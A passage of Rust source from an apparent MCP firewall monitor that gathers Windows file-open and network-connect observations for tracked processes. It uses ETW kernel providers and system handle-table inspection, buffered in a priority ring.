/// [`McpRuntimeObservation`] entries (cross-platform testable).
pub fn normalize_windows_open_file_observations(
    pid: u32,
    raw_paths: &[String],
    volume_map: &[(String, String)],
    max_obs: usize,
) -> Vec<McpRuntimeObservation> {
    if max_obs == 0 {
        return Vec::new();
    }
    let mut seen = HashSet::new();
    let mut out = Vec::new();
    for raw in raw_paths {
        if out.len() >= max_obs {
            break;
        }
        let Some(resolved) = resolve_windows_nt_device_path(raw, volume_map) else {
            continue;
        };
        let dedup_key = resolved.replace('\\', "/").to_ascii_lowercase();
        if seen.insert(dedup_key) {
            out.push(McpRuntimeObservation {
                pid,
                kind: McpTelemetryEventKind::FileOpen,
                target: resolved,
                source: "win_handle".to_string(),
            });
        }
    }
    out
}

/// `Microsoft-Windows-Kernel-Network` ETW provider GUID (`{7dd42a49-5329-4832-8dfd-43d979153a88}`).
pub const WINDOWS_MCP_ETW_KERNEL_NETWORK_GUID_U128: u128 = 0x7dd42a49_5329_4832_8dfd_43d979153a88;
/// `Microsoft-Windows-Kernel-File` ETW provider GUID (`{edd08927-9cc4-4e65-b970-c2560fb5c289}`).
pub const WINDOWS_MCP_ETW_KERNEL_FILE_GUID_U128: u128 = 0xedd08927_9cc4_4e65_b970_c2560fb5c289;

fn decode_utf16le_nul_str(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 2 {
        return None;
    }
    let mut units = Vec::with_capacity(bytes.len() / 2);
    for chunk in bytes.as_chunks::<2>().0 {
        let u = u16::from_le_bytes([chunk[0], chunk[1]]);
        if u == 0 {
            break;
        }
        units.push(u);
    }
    (!units.is_empty()).then(|| String::from_utf16_lossy(&units))
}

/// Decodes a `Microsoft-Windows-Kernel-File` ETW `EVENT_RECORD` (`FileCreate`=12,
/// `CreateNewFile`=30, `NameCreate`=10) into a normalized [`McpRuntimeObservation`].
///
/// Resolves `\Device\HarddiskVolume...`, `\\?\C:\...`, `\??\C:\...`, and `C:\...` paths while
/// filtering out non-filesystem devices (pipes, sockets, console).
pub fn parse_windows_etw_file_open_observation(
    event_id: u16,
    header_pid: u32,
    is_64bit: bool,
    payload: &[u8],
    volume_map: &[(String, String)],
) -> Option<McpRuntimeObservation> {
    let ptr_size: usize = if is_64bit { 8 } else { 4 };
    let path_offset = match event_id {
        12 | 30 => ptr_size * 2 + 16,
        10 => ptr_size,
        _ => return None,
    };
    if payload.len() <= path_offset + 2 {
        return None;
    }
    let raw_path = decode_utf16le_nul_str(&payload[path_offset..])?;
    let resolved = resolve_windows_nt_device_path(&raw_path, volume_map)?;
    Some(McpRuntimeObservation {
        pid: header_pid,
        kind: McpTelemetryEventKind::FileOpen,
        target: resolved,
        source: "windows_etw_file".to_string(),
    })
}

/// Decodes a `Microsoft-Windows-Kernel-Network` ETW `EVENT_RECORD` (TCP/UDP IPv4/IPv6) into an
/// [`McpRuntimeObservation`] targeting `ip:port` / `[ip]:port`.
pub fn parse_windows_etw_network_connect_observation(
    event_id: u16,
    header_pid: u32,
    payload: &[u8],
) -> Option<McpRuntimeObservation> {
    let ev = crate::network::parse_windows_etw_network_record(event_id, header_pid, payload)?;
    if ev.remote_port == 0 {
        return None;
    }
    let target = if ev.is_ipv6 {
        format!("[{}]:{}", ev.remote_addr, ev.remote_port)
    } else {
        format!("{}:{}", ev.remote_addr, ev.remote_port)
    };
    Some(McpRuntimeObservation {
        pid: ev.pid,
        kind: McpTelemetryEventKind::SocketConnect,
        target,
        source: "windows_etw_net".to_string(),
    })
}

/// Bounded ring buffer retaining transient ETW file-open and network-connect observations
/// between `sample_mcp_firewall` polls, prioritizing security-relevant events under pressure.
#[derive(Debug)]
pub struct McpEtwObservationRing {
    cap: usize,
    inner: Mutex<VecDeque<McpRuntimeObservation>>,
}

impl McpEtwObservationRing {
    /// Creates a bounded ring with capacity `cap` (minimum 1).
    pub fn new(cap: usize) -> Self {
        let cap = cap.max(1);
        Self {
            cap,
            inner: Mutex::new(VecDeque::with_capacity(cap.min(512))),
        }
    }

    /// Appends an observation, evicting the oldest low-interest entry when full.
    pub fn push(&self, obs: McpRuntimeObservation) {
        let Ok(mut guard) = self.inner.lock() else {
            return;
        };
        if guard.len() >= self.cap {
            let evict_pos = guard.iter().position(|existing| match existing.kind {
                McpTelemetryEventKind::FileOpen | McpTelemetryEventKind::FileLock => {
                    !is_sensitive_credential_path(&existing.target, None)
                }
                McpTelemetryEventKind::SocketConnect => {
                    !is_public_or_external_endpoint(&existing.target)
                }
                McpTelemetryEventKind::ProcessExec => false,
            });
            if let Some(pos) = evict_pos {
                let _ = guard.remove(pos);
            } else {
                let _ = guard.pop_front();
            }
        }
        guard.push_back(obs);
    }

    /// Drains all buffered observations belonging to `pids` (preserving entries for other PIDs).
    pub fn drain_for_pids(&self, pids: &[u32]) -> Vec<McpRuntimeObservation> {
        if pids.is_empty() {
            return Vec::new();
        }
        let target_set: HashSet<u32> = pids.iter().copied().collect();
        let Ok(mut guard) = self.inner.lock() else {
            return Vec::new();
        };
        let mut matched = Vec::new();
        let mut retained = VecDeque::with_capacity(guard.len());
        while let Some(obs) = guard.pop_front() {
            if target_set.contains(&obs.pid) {
                matched.push(obs);
            } else {
                retained.push_back(obs);
            }
        }
        *guard = retained;
        matched
    }

    /// Returns the number of currently buffered observations.
    pub fn len(&self) -> usize {
        self.inner.lock().map(|g| g.len()).unwrap_or(0)
    }

    /// Returns `true` when empty.
    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }
}

#[cfg(target_os = "windows")]
mod windows_mcp_etw {
    use super::*;
    use std::ffi::c_void;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::{Arc, OnceLock};

    use windows_sys::Win32::Foundation::{ERROR_ALREADY_EXISTS, ERROR_SUCCESS};
    use windows_sys::Win32::Storage::FileSystem::QueryDosDeviceW;
    use windows_sys::Win32::System::Diagnostics::Etw::{
        CONTROLTRACE_HANDLE, CloseTrace, ControlTraceW, EVENT_CONTROL_CODE_ENABLE_PROVIDER,
        EVENT_RECORD, EVENT_TRACE_CONTROL_STOP, EVENT_TRACE_LOGFILEW, EVENT_TRACE_LOGFILEW_0,
        EVENT_TRACE_LOGFILEW_1, EVENT_TRACE_PROPERTIES, EVENT_TRACE_REAL_TIME_MODE, EnableTraceEx2,
        OpenTraceW, PROCESS_TRACE_MODE_EVENT_RECORD, PROCESS_TRACE_MODE_REAL_TIME,
        PROCESSTRACE_HANDLE, ProcessTrace, StartTraceW, TRACE_LEVEL_INFORMATION,
        WNODE_FLAG_TRACED_GUID,
    };
    use windows_sys::core::GUID;

    const SESSION_NAME: &str = "BroomieMcpFirewallEtw";
    const INVALID_TRACE_HANDLE: u64 = u64::MAX;
    const EVENT_HEADER_FLAG_64_BIT_HEADER: u16 = 0x0040;
    const KERNEL_FILE_KEYWORD_FILENAME_AND_CREATE: u64 = 0x0000_0000_0000_0090;
    const NET_GUID: GUID = GUID::from_u128(WINDOWS_MCP_ETW_KERNEL_NETWORK_GUID_U128);
    const FILE_GUID: GUID = GUID::from_u128(WINDOWS_MCP_ETW_KERNEL_FILE_GUID_U128);

    fn guids_eq(a: &GUID, b: &GUID) -> bool {
        a.data1 == b.data1 && a.data2 == b.data2 && a.data3 == b.data3 && a.data4 == b.data4
    }

    fn alloc_props(props_size: usize, wide_name: &[u16]) -> (Vec<u64>, usize) {
        let name_bytes = std::mem::size_of_val(wide_name);
        let total = props_size.saturating_add(name_bytes);
        let mut buf = vec![0u64; total.div_ceil(std::mem::size_of::<u64>())];
        if !wide_name.is_empty() {
            // SAFETY: `buf` has at least `props_size + name_bytes` bytes.
            unsafe {
                std::ptr::copy_nonoverlapping(
                    wide_name.as_ptr().cast::<u8>(),
                    buf.as_mut_ptr().cast::<u8>().add(props_size),
                    name_bytes,
                );
            }
        }
        (buf, total)
    }

    fn build_volume_map() -> Vec<(String, String)> {
        let mut volume_map = Vec::new();
        let mut dos_buf = [0u16; 512];
        for letter in b'A'..=b'Z' {
            let drive_str = format!("{}:", letter as char);
            let drive_w: [u16; 3] = [u16::from(letter), u16::from(b':'), 0];
            // SAFETY: `drive_w` is NUL-terminated and `dos_buf` holds 512 UTF-16 code units.
            let len = unsafe {
                QueryDosDeviceW(drive_w.as_ptr(), dos_buf.as_mut_ptr(), dos_buf.len() as u32)
            } as usize;
            if len > 0 {
                let end = dos_buf[..len.min(dos_buf.len())]
                    .iter()
                    .position(|&u| u == 0)
                    .unwrap_or(len.min(dos_buf.len()));
                let nt_name = String::from_utf16_lossy(&dos_buf[..end]);
                if !nt_name.is_empty() {
                    volume_map.push((nt_name, drive_str));
                }
            }
        }
        volume_map
    }

    struct McpEtwState {
        ring: McpEtwObservationRing,
        volume_map: Vec<(String, String)>,
        stop: AtomicBool,
    }

    unsafe extern "system" fn buffer_cb(logfile: *mut EVENT_TRACE_LOGFILEW) -> u32 {
        if logfile.is_null() {
            return 0;
        }
        // SAFETY: `logfile.Context` points to `Arc<McpEtwState>` owned by the consumer thread.
        let ptr = unsafe { (*logfile).Context };
        if ptr.is_null() {
            return 0;
        }
        // SAFETY: `ptr` remains live until `ProcessTrace` returns.
        let state = unsafe { &*(ptr as *const McpEtwState) };
        if state.stop.load(Ordering::Relaxed) {
            0
        } else {
            1
        }
    }

    unsafe extern "system" fn record_cb(record: *mut EVENT_RECORD) {
        if record.is_null() {
            return;
        }
        // SAFETY: `record` is provided by ETW `ProcessTrace`.
        let rec = unsafe { &*record };
        if rec.UserContext.is_null() || rec.UserData.is_null() || rec.UserDataLength == 0 {
            return;
        }
        // SAFETY: `UserContext` points to `McpEtwState` kept alive by the consumer thread.
        let state = unsafe { &*(rec.UserContext as *const McpEtwState) };
        if state.stop.load(Ordering::Relaxed) {
            return;
        }
        // SAFETY: `UserData` is valid for `UserDataLength` bytes during the callback.
        let payload = unsafe {
            std::slice::from_raw_parts(rec.UserData.cast::<u8>(), usize::from(rec.UserDataLength))
        };
        let pid = rec.EventHeader.ProcessId;
        let event_id = rec.EventHeader.EventDescriptor.Id;
        if guids_eq(&rec.EventHeader.ProviderId, &FILE_GUID) {
            let is_64bit = (rec.EventHeader.Flags & EVENT_HEADER_FLAG_64_BIT_HEADER) != 0;
            if let Some(obs) = parse_windows_etw_file_open_observation(
                event_id,
                pid,
                is_64bit,
                payload,
                &state.volume_map,
            ) {
                state.ring.push(obs);
            }
        } else if guids_eq(&rec.EventHeader.ProviderId, &NET_GUID)
            && let Some(obs) = parse_windows_etw_network_connect_observation(event_id, pid, payload)
        {
            state.ring.push(obs);
        }
    }

    struct WindowsMcpEtwSession {
        session_name_wide: Vec<u16>,
        control_handle: CONTROLTRACE_HANDLE,
        trace_handle: PROCESSTRACE_HANDLE,
        state: Arc<McpEtwState>,
        worker: Option<std::thread::JoinHandle<()>>,
    }

    impl WindowsMcpEtwSession {
        fn start() -> Option<Self> {
            let session_name_wide: Vec<u16> = SESSION_NAME
                .encode_utf16()
                .chain(std::iter::once(0))
                .collect();
            let props_size = std::mem::size_of::<EVENT_TRACE_PROPERTIES>();
            let (mut backing, total_bytes) = alloc_props(props_size, &session_name_wide);

            let init_props = |buf: &mut [u64]| {
                // SAFETY: `buf` is 8-byte aligned and sized for `EVENT_TRACE_PROPERTIES`.
                let props = unsafe { &mut *(buf.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>()) };
                *props = EVENT_TRACE_PROPERTIES::default();
                props.Wnode.BufferSize = total_bytes as u32;
                props.Wnode.Flags = WNODE_FLAG_TRACED_GUID;
                props.Wnode.ClientContext = 1;
                props.BufferSize = 64;
                props.MinimumBuffers = 2;
                props.MaximumBuffers = 8;
                props.FlushTimer = 1;
                props.LogFileMode = EVENT_TRACE_REAL_TIME_MODE;
                props.LoggerNameOffset = props_size as u32;
            };

            init_props(&mut backing);
            let mut control_handle = CONTROLTRACE_HANDLE { Value: 0 };
            // SAFETY: Starting read-only ETW trace session (returns ERROR_ACCESS_DENIED when non-Admin).
            let mut rc = unsafe {
                StartTraceW(
                    &mut control_handle,
                    session_name_wide.as_ptr(),
                    backing.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>(),
                )
            };
            if rc == ERROR_ALREADY_EXISTS {
                let (mut stop_buf, _) = alloc_props(props_size, &session_name_wide);
                init_props(&mut stop_buf);
                // SAFETY: Stop stale session before retry.
                unsafe {
                    let _ = ControlTraceW(
                        CONTROLTRACE_HANDLE { Value: 0 },
                        session_name_wide.as_ptr(),
                        stop_buf.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>(),
                        EVENT_TRACE_CONTROL_STOP,
                    );
                }
                init_props(&mut backing);
                // SAFETY: Retry `StartTraceW`.
                rc = unsafe {
                    StartTraceW(
                        &mut control_handle,
                        session_name_wide.as_ptr(),
                        backing.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>(),
                    )
                };
            }
            if rc != ERROR_SUCCESS {
                return None;
            }

            // SAFETY: Enable read-only Kernel-Network and Kernel-File providers.
            let rc_net = unsafe {
                EnableTraceEx2(
                    control_handle,
                    &NET_GUID,
                    EVENT_CONTROL_CODE_ENABLE_PROVIDER,
                    TRACE_LEVEL_INFORMATION as u8,
                    u64::MAX,
                    0,
                    0,
                    std::ptr::null(),
                )
            };
            // SAFETY: Enable read-only Kernel-File provider (Create/FileName).
            let rc_file = unsafe {
                EnableTraceEx2(
                    control_handle,
                    &FILE_GUID,
                    EVENT_CONTROL_CODE_ENABLE_PROVIDER,
                    TRACE_LEVEL_INFORMATION as u8,
                    KERNEL_FILE_KEYWORD_FILENAME_AND_CREATE,
                    0,
                    0,
                    std::ptr::null(),
                )
            };
            if rc_net != ERROR_SUCCESS && rc_file != ERROR_SUCCESS {
                // SAFETY: Neither provider enabled; stop session cleanly.
                unsafe {
                    let _ = ControlTraceW(
                        control_handle,
                        session_name_wide.as_ptr(),
                        backing.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>(),
                        EVENT_TRACE_CONTROL_STOP,
                    );
                }
                return None;
            }

            let state = Arc::new(McpEtwState {
                ring: McpEtwObservationRing::new(4096),
                volume_map: build_volume_map(),
                stop: AtomicBool::new(false),
            });

            let mut logger_name_mut = session_name_wide.clone();
            let mut logfile = EVENT_TRACE_LOGFILEW {
                LoggerName: logger_name_mut.as_mut_ptr(),
                Anonymous1: EVENT_TRACE_LOGFILEW_0 {
                    ProcessTraceMode: PROCESS_TRACE_MODE_REAL_TIME
                        | PROCESS_TRACE_MODE_EVENT_RECORD,
                },
                Anonymous2: EVENT_TRACE_LOGFILEW_1 {
                    EventRecordCallback: Some(record_cb),
                },
                BufferCallback: Some(buffer_cb),
                Context: Arc::as_ptr(&state) as *mut c_void,
                ..EVENT_TRACE_LOGFILEW::default()
            };

            // SAFETY: Opening trace handle for live ETW consumption.
            let trace_handle = unsafe { OpenTraceW(&mut logfile) };
            if trace_handle.Value == INVALID_TRACE_HANDLE {
                // SAFETY: `OpenTraceW` failed; stop trace cleanly.
                unsafe {
                    let _ = ControlTraceW(
                        control_handle,
                        session_name_wide.as_ptr(),
                        backing.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>(),
                        EVENT_TRACE_CONTROL_STOP,
                    );
                }
                return None;
            }

            let thread_state = Arc::clone(&state);
            let h_val = trace_handle.Value;
            let worker = std::thread::Builder::new()
                .name("broomie-mcp-etw".to_string())
                .spawn(move || {
                    let _keep = thread_state;
                    let handles = [PROCESSTRACE_HANDLE { Value: h_val }];
                    // SAFETY: `handles[0]` is a valid ETW handle and `_keep` outlives `ProcessTrace`.
                    unsafe {
                        let _ =
                            ProcessTrace(handles.as_ptr(), 1, std::ptr::null(), std::ptr::null());
                    }
                })
                .ok()?;

            Some(Self {
                session_name_wide,
                control_handle,
                trace_handle,
                state,
                worker: Some(worker),
            })
        }
    }

    impl Drop for WindowsMcpEtwSession {
        fn drop(&mut self) {
            self.state.stop.store(true, Ordering::Relaxed);
            let props_size = std::mem::size_of::<EVENT_TRACE_PROPERTIES>();
            let (mut backing, total_bytes) = alloc_props(props_size, &self.session_name_wide);
            // SAFETY: Cleanly stop and close ETW trace session on drop.
            unsafe {
                let props = &mut *(backing.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>());
                *props = EVENT_TRACE_PROPERTIES::default();
                props.Wnode.BufferSize = total_bytes as u32;
                props.LoggerNameOffset = props_size as u32;
                let _ = ControlTraceW(
                    self.control_handle,
                    self.session_name_wide.as_ptr(),
                    props,
                    EVENT_TRACE_CONTROL_STOP,
                );
                let _ = CloseTrace(self.trace_handle);
            }
            if let Some(worker) = self.worker.take() {
                drop(worker.join());
            }
        }
    }

    static SESSION: OnceLock<Option<WindowsMcpEtwSession>> = OnceLock::new();

    pub fn drain_for_pids(pids: &[u32]) -> Vec<McpRuntimeObservation> {
        // Opt-in only when privileged/Admin; returns empty cleanly on unprivileged hosts.
        let Some(session) = SESSION.get_or_init(WindowsMcpEtwSession::start).as_ref() else {
            return Vec::new();
        };
        session.state.ring.drain_for_pids(pids)
    }
}

#[cfg(target_os = "windows")]
fn collect_os_fd_observations(pids: &[u32]) -> Vec<McpRuntimeObservation> {
    let mut etw_obs = windows_mcp_etw::drain_for_pids(pids);
    let handle_obs = collect_windows_handle_observations(pids);
    etw_obs.extend(handle_obs);
    etw_obs
}

/// Maximum persistent/replacement worker threads ever kept alive simultaneously for Windows
/// kernel handle inspection so wedged driver handles cannot leak unbounded threads across polls.
pub const MAX_WINDOWS_HANDLE_WORKERS: usize = 2;

/// Reusable single-worker, hard-capped thread pool for timeout-bounded blocking OS handle probes.
///
/// Reuses one persistent worker thread across polls (zero per-poll thread spawning). If a kernel
/// handle hangs past `timeout`, the stalled worker is detached and a replacement is spawned ONLY
/// while `live_workers < max_workers`, strictly preventing unbounded thread leaks across polls.
#[cfg_attr(not(target_os = "windows"), allow(dead_code))]
pub(crate) struct BoundedHandleWorkerPool<Req: Send + 'static, Res: Send + 'static> {
    max_workers: usize,
    live_workers: std::sync::Arc<std::sync::atomic::AtomicUsize>,
    #[cfg(test)]
    total_spawned: usize,
    active: Option<(std::sync::mpsc::Sender<Req>, std::sync::mpsc::Receiver<Res>)>,
    worker_fn: std::sync::Arc<dyn Fn(Req) -> Res + Send + Sync>,
}

#[cfg_attr(not(target_os = "windows"), allow(dead_code))]
impl<Req: Send + 'static, Res: Send + 'static> BoundedHandleWorkerPool<Req, Res> {
    pub(crate) fn new(
        max_workers: usize,
        worker_fn: impl Fn(Req) -> Res + Send + Sync + 'static,
    ) -> Self {
        Self {
            max_workers: max_workers.max(1),
            live_workers: std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0)),
            #[cfg(test)]
            total_spawned: 0,
            active: None,
            worker_fn: std::sync::Arc::new(worker_fn),
        }
    }

    pub(crate) fn live_workers(&self) -> usize {
        self.live_workers.load(std::sync::atomic::Ordering::Acquire)
    }

    #[cfg(test)]
    pub(crate) fn total_spawned(&self) -> usize {
        self.total_spawned
    }

    fn ensure_worker(&mut self) -> bool {
        if self.active.is_some() {
            return true;
        }
        if self.live_workers() >= self.max_workers {
            return false;
        }
        let (req_tx, req_rx) = std::sync::mpsc::channel::<Req>();
        let (res_tx, res_rx) = std::sync::mpsc::channel::<Res>();
        let live = std::sync::Arc::clone(&self.live_workers);
        let work = std::sync::Arc::clone(&self.worker_fn);
        live.fetch_add(1, std::sync::atomic::Ordering::AcqRel);
        #[cfg(test)]
        {
            self.total_spawned = self.total_spawned.saturating_add(1);
        }
        std::thread::spawn(move || {
            struct LiveWorkerDropGuard(std::sync::Arc<std::sync::atomic::AtomicUsize>);
            impl Drop for LiveWorkerDropGuard {
                fn drop(&mut self) {
                    self.0.fetch_sub(1, std::sync::atomic::Ordering::AcqRel);
                }
            }
            let _guard = LiveWorkerDropGuard(live);
            while let Ok(req) = req_rx.recv() {
                let res = work(req);
                if res_tx.send(res).is_err() {
                    break;
                }
            }
        });
        self.active = Some((req_tx, res_rx));
        true
    }

    /// Executes `req` on the reusable worker within `timeout`.
    /// Returns `Ok(res)` on completion, `Err(Some(req))` if the pool is at capacity and could not
    /// accept `req` (caller retains ownership to clean up), or `Err(None)` if the request timed
    /// out on a stalled worker (worker owns `req`).
    pub(crate) fn query(
        &mut self,
        req: Req,
        timeout: std::time::Duration,
    ) -> Result<Res, Option<Req>> {
        if !self.ensure_worker() {
            return Err(Some(req));
        }
        let Some((req_tx, res_rx)) = self.active.as_ref() else {
            return Err(Some(req));
        };
        if let Err(send_err) = req_tx.send(req) {
            self.active = None;
            return Err(Some(send_err.0));
        }
        match res_rx.recv_timeout(timeout) {
            Ok(res) => Ok(res),
            Err(_) => {
                // Detach stalled worker without spawning unconditionally; `live_workers` cap bounds leaks.
                self.active = None;
                Err(None)
            }
        }
    }
}

#[cfg(target_os = "windows")]
fn windows_handle_inspector_pool()
-> &'static std::sync::Mutex<BoundedHandleWorkerPool<usize, Option<String>>> {
    static POOL: std::sync::OnceLock<
        std::sync::Mutex<BoundedHandleWorkerPool<usize, Option<String>>>,
    > = std::sync::OnceLock::new();
    POOL.get_or_init(|| {
        std::sync::Mutex::new(BoundedHandleWorkerPool::new(
            MAX_WINDOWS_HANDLE_WORKERS,
            inspect_duplicated_windows_handle,
        ))
    })
}

#[cfg(target_os = "windows")]
fn inspect_duplicated_windows_handle(raw_h: usize) -> Option<String> {
    use windows_sys::Win32::Foundation::{CloseHandle, HANDLE};
    use windows_sys::Win32::Storage::FileSystem::{
        FILE_NAME_NORMALIZED, FILE_TYPE_DISK, GetFileType, GetFinalPathNameByHandleW,
    };

    let h = raw_h as HANDLE;
    // SAFETY: `h` is an owned duplicated handle transferred to the bounded worker thread.
    let ftype = unsafe { GetFileType(h) };
    let resolved = if ftype == FILE_TYPE_DISK {
        let mut path_buf = vec![0u16; 1024];
        // SAFETY: `h` is a valid disk file handle and `path_buf` has 1024 u16 slots.
        let written = unsafe {
            GetFinalPathNameByHandleW(
                h,
                path_buf.as_mut_ptr(),
                path_buf.len() as u32,
                FILE_NAME_NORMALIZED,
            )
        } as usize;
        if written > 0 && written < path_buf.len() {
            Some(String::from_utf16_lossy(&path_buf[..written]))
        } else {
            None
        }
    } else {
        None
    };
    // SAFETY: Worker owns the duplicated handle and closes it immediately.
    unsafe {
        let _ = CloseHandle(h);
    }
    resolved
}

#[cfg(target_os = "windows")]
fn collect_windows_handle_observations(pids: &[u32]) -> Vec<McpRuntimeObservation> {
    use std::ffi::c_void;
    use std::os::windows::ffi::OsStrExt;
    use std::os::windows::io::AsRawHandle;
    use std::time::{Duration, Instant};

    use windows_sys::Win32::Foundation::{
        CloseHandle, DUPLICATE_SAME_ACCESS, DuplicateHandle, FreeLibrary, HANDLE, HMODULE,
        INVALID_HANDLE_VALUE,
    };
    use windows_sys::Win32::Storage::FileSystem::QueryDosDeviceW;
    use windows_sys::Win32::System::LibraryLoader::{
        GetProcAddress, LOAD_LIBRARY_SEARCH_SYSTEM32, LoadLibraryExW,
    };
    use windows_sys::Win32::System::Threading::{
        GetCurrentProcess, OpenProcess, PROCESS_DUP_HANDLE,
    };

    const SYSTEM_EXTENDED_HANDLE_INFORMATION: u32 = 64;
    const STATUS_INFO_LENGTH_MISMATCH: i32 = -1073741820; // 0xC0000004
    const MAX_HANDLE_BUF_BYTES: usize = 16 * 1024 * 1024;
    const MAX_TOTAL_HANDLES: usize = 2048;
    const TOTAL_BUDGET: Duration = Duration::from_millis(1200);
    const PER_HANDLE_TIMEOUT: Duration = Duration::from_millis(40);

    #[repr(C)]
    struct SystemHandleTableEntryInfoEx {
        object: *mut c_void,
        unique_process_id: usize,
        handle_value: usize,
        granted_access: u32,
        creator_back_trace_index: u16,
        object_type_index: u16,
        handle_attributes: u32,
        reserved: u32,
    }

    struct HandleGuard(HANDLE);
    impl Drop for HandleGuard {
        fn drop(&mut self) {
            if !self.0.is_null() && self.0 != INVALID_HANDLE_VALUE {
                // SAFETY: `self.0` is an owned Win32 handle.
                unsafe {
                    let _ = CloseHandle(self.0);
                }
            }
        }
    }

    struct LibGuard(HMODULE);
    impl Drop for LibGuard {
        fn drop(&mut self) {
            if !self.0.is_null() {
                // SAFETY: `self.0` was loaded via `LoadLibraryExW`.
                unsafe {
                    let _ = FreeLibrary(self.0);
                }
            }
        }
    }

    if pids.is_empty() {
        return Vec::new();
    }
    let deadline = Instant::now() + TOTAL_BUDGET;
    let target_pids: HashSet<u32> = pids.iter().copied().collect();

    // Resolve `NtQuerySystemInformation` from System32 `ntdll.dll`.
    let ntdll_w: Vec<u16> = std::ffi::OsStr::new("ntdll.dll")
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();
    // SAFETY: System32-only DLL lookup prevents DLL planting.
    let ntdll = unsafe {
        LoadLibraryExW(
            ntdll_w.as_ptr(),
            std::ptr::null_mut(),
            LOAD_LIBRARY_SEARCH_SYSTEM32,
        )
    };
    let _ntdll_guard = LibGuard(ntdll);
    if ntdll.is_null() {
        return Vec::new();
    }

    type FnNtQuerySystemInformation =
        unsafe extern "system" fn(u32, *mut c_void, u32, *mut u32) -> i32;
    // SAFETY: `NtQuerySystemInformation` is exported by `ntdll.dll` with stdcall ABI.
    let Some(nt_query_sys_info) = (unsafe {
        GetProcAddress(ntdll, c"NtQuerySystemInformation".as_ptr().cast())
            .map(|p| std::mem::transmute::<_, FnNtQuerySystemInformation>(p))
    }) else {
        return Vec::new();
    };

    // Open our own executable read-only so we can identify the boot-specific `File` ObjectTypeIndex
    // directly from the handle table without invoking `NtQueryObject` on foreign handles.
    let probe_file = std::env::current_exe()
        .ok()
        .and_then(|p| std::fs::File::open(p).ok());
    let probe_handle_val = probe_file.as_ref().map(|f| f.as_raw_handle() as usize);
    let self_pid = std::process::id() as usize;

    let mut buf_size: usize = 1024 * 1024;
    let mut buf: Vec<u8> = Vec::new();
    let mut ok_query = false;
    for _ in 0..6 {
        buf.resize(buf_size, 0);
        let mut needed: u32 = 0;
        // SAFETY: `buf` provides `buf_size` writable bytes for `SystemExtendedHandleInformation`.
        let status = unsafe {
            nt_query_sys_info(
                SYSTEM_EXTENDED_HANDLE_INFORMATION,
                buf.as_mut_ptr().cast(),
                u32::try_from(buf.len()).unwrap_or(u32::MAX),
                &mut needed,
            )
        };
        if status >= 0 {
            ok_query = true;
            break;
        }
        if status == STATUS_INFO_LENGTH_MISMATCH {
            let next_size = (needed as usize).max(buf_size.saturating_mul(2));
            if next_size > MAX_HANDLE_BUF_BYTES {
                break;
            }
            buf_size = next_size;
        } else {
            break;
        }
    }
    if !ok_query || buf.len() < 2 * std::mem::size_of::<usize>() {
        return Vec::new();
    }

    let entry_size = std::mem::size_of::<SystemHandleTableEntryInfoEx>();
    let header_size = 2 * std::mem::size_of::<usize>();
    // SAFETY: `buf.len() >= header_size` and `usize` is read via unaligned pointer.
    let num_handles = unsafe { std::ptr::read_unaligned(buf.as_ptr().cast::<usize>()) };
    let max_entries_in_buf = (buf.len() - header_size) / entry_size;
    let entry_count = num_handles.min(max_entries_in_buf);

    let mut file_type_index: Option<u16> = None;
    let mut handles_by_pid: HashMap<u32, Vec<(usize, u16, u32)>> = HashMap::new();

    // First pass: discover `file_type_index` so non-file handles cannot fill per-PID caps
    // and evict genuine file handles during the collection pass below.
    for idx in 0..entry_count {
        let offset = header_size + idx * entry_size;
        // SAFETY: `offset + entry_size <= buf.len()` by `entry_count` bound above.
        let entry = unsafe {
            std::ptr::read_unaligned(
                buf.as_ptr()
                    .add(offset)
                    .cast::<SystemHandleTableEntryInfoEx>(),
            )
        };
        if entry.unique_process_id == self_pid && probe_handle_val == Some(entry.handle_value) {
            file_type_index = Some(entry.object_type_index);
            break;
        }
    }

    for idx in 0..entry_count {
        let offset = header_size + idx * entry_size;
        // SAFETY: `offset + entry_size <= buf.len()` by `entry_count` bound above.
        let entry = unsafe {
            std::ptr::read_unaligned(
                buf.as_ptr()
                    .add(offset)
                    .cast::<SystemHandleTableEntryInfoEx>(),
            )
        };
        if let Some(ft) = file_type_index
            && entry.object_type_index != ft
        {
            continue;
        }
        if let Ok(pid_u32) = u32::try_from(entry.unique_process_id)
            && target_pids.contains(&pid_u32)
            && !is_windows_pipe_hang_access_mask(entry.granted_access)
        {
            let list = handles_by_pid.entry(pid_u32).or_default();
            if list.len() < MAX_WINDOWS_FD_OBSERVATIONS_PER_PID * 2 {
                list.push((
                    entry.handle_value,
                    entry.object_type_index,
                    entry.granted_access,
                ));
            }
        }
    }
    drop(probe_file);

    // Build DOS drive -> NT device prefix table once (`A:`..`Z:`).
    let mut volume_map: Vec<(String, String)> = Vec::new();
    let mut dos_buf = [0u16; 512];
    for letter in b'A'..=b'Z' {
        let drive_str = format!("{}:", letter as char);
        let drive_w: [u16; 3] = [u16::from(letter), u16::from(b':'), 0];
        // SAFETY: `drive_w` is NUL-terminated and `dos_buf` holds 512 UTF-16 code units.
        let len = unsafe {
            QueryDosDeviceW(drive_w.as_ptr(), dos_buf.as_mut_ptr(), dos_buf.len() as u32)
        } as usize;
        if len > 0 {
            let end = dos_buf[..len.min(dos_buf.len())]
                .iter()
                .position(|&u| u == 0)
                .unwrap_or(len.min(dos_buf.len()));
            let nt_name = String::from_utf16_lossy(&dos_buf[..end]);
            if !nt_name.is_empty() {
                volume_map.push((nt_name, drive_str));
            }
        }
    }

    // SAFETY: `GetCurrentProcess` returns a pseudo-handle that never needs closing.
    let current_proc = unsafe { GetCurrentProcess() };
    let mut out = Vec::new();
    let mut inspected_total = 0usize;

    // Reuse a persistent, hard-capped handle-inspector worker pool across polls so neither
    // per-poll thread spawning nor stalled kernel handles can leak unbounded threads.
    let Ok(mut pool) = windows_handle_inspector_pool().lock() else {
        return out;
    };

    let mut worker_stalled = false;
    for &pid in pids {
        if worker_stalled || Instant::now() >= deadline || inspected_total >= MAX_TOTAL_HANDLES {
            break;
        }
